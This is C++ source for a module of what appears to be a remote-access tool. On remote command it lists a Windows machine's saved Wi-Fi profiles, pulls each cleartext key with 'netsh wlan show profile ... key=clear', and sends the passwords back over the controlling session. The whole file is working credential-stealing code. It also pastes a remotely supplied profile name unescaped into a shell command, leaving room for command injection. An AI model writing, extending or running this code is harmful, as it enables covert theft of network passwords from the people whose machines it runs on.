#include "modules/wifi_scanner.hpp"
#include "core/session.hpp"

WifiScanner::WifiScanner() {}
WifiScanner::~WifiScanner() {}

void WifiScanner::start(std::shared_ptr<Session> session, const std::string& sub_action, const std::vector<std::string>& args) {}
void WifiScanner::stop(std::shared_ptr<Session> session, const std::string& sub_action, const std::vector<std::string>& args) {}
void WifiScanner::run(std::shared_ptr<Session> session, const std::string& sub_action, const std::vector<std::string>& args) {
    if (sub_action.empty()) return;

    if (sub_action == "getall") {
        auto profiles = get_all_profiles();
        std::string result;
        for (const auto& profile : profiles) {
            result += profile + "\n";
        }
        session->send_text((uint8_t*)result.c_str(), result.size());
    }
    else if (sub_action == "passall") {
        auto profiles = get_all_profiles();
        std::string result;
        for (const auto& profile : profiles) {
            std::string password = get_wifi_password(profile);
            result = "Profile: " + profile + " | Password: " + password;
            session->send_text((uint8_t*)result.c_str(), result.size());
        }
        session->send_text((uint8_t*)result.c_str(), result.size());
    }
    else if (sub_action == "pass" && args.size()) {
        std::string profile = args[0];
        std::string password = get_wifi_password(profile);
        std::string result = "Profile: " + profile + " | Password: " + password + "\n";
        session->send_text((uint8_t*)result.c_str(), result.size());
    }
}

// -------------------------------- PRIVATE METHODS --------------------------------

std::vector<std::string> WifiScanner::get_all_profiles() const {
    std::vector<std::string> profiles;

    // Command to get Wi-Fi profiles
    FILE* pipe = _popen("netsh wlan show profiles", "r");
    if (!pipe) return profiles;

    char buffer[256];
    while (fgets(buffer, sizeof(buffer), pipe)) {
        std::string line(buffer);
        std::size_t pos = line.find("All User Profile");
        if (pos != std::string::npos) {
            std::size_t start = line.find(":");
            if (start != std::string::npos) {
                std::string profile = line.substr(start + 1);
                // Trim whitespace
                profile.erase(0, profile.find_first_not_of(" \t\n\r\f\v"));
                profile.erase(profile.find_last_not_of(" \t\n\r\f\v") + 1);
                profiles.push_back(profile);
            }
        }
    }
    _pclose(pipe);
    return profiles;
}
std::string WifiScanner::get_wifi_password(const std::string& profile) const {
    std::string password;

    std::string command = "netsh wlan show profile name=\"" + profile + "\" key=clear";
    FILE* pipe = _popen(command.c_str(), "r");
    if (!pipe) return password;

    char buffer[256];
    while (fgets(buffer, sizeof(buffer), pipe)) {
        std::string line(buffer);
        std::size_t pos = line.find("Key Content");
        if (pos != std::string::npos) {
            std::size_t start = line.find(":");
            if (start != std::string::npos) {
                password = line.substr(start + 1);
                // Trim whitespace
                password.erase(0, password.find_first_not_of(" \t\n\r\f\v"));
                password.erase(password.find_last_not_of(" \t\n\r\f\v") + 1);
                break;
            }
        } else password = "<No Password>";
    }
    _pclose(pipe);
    return password;
}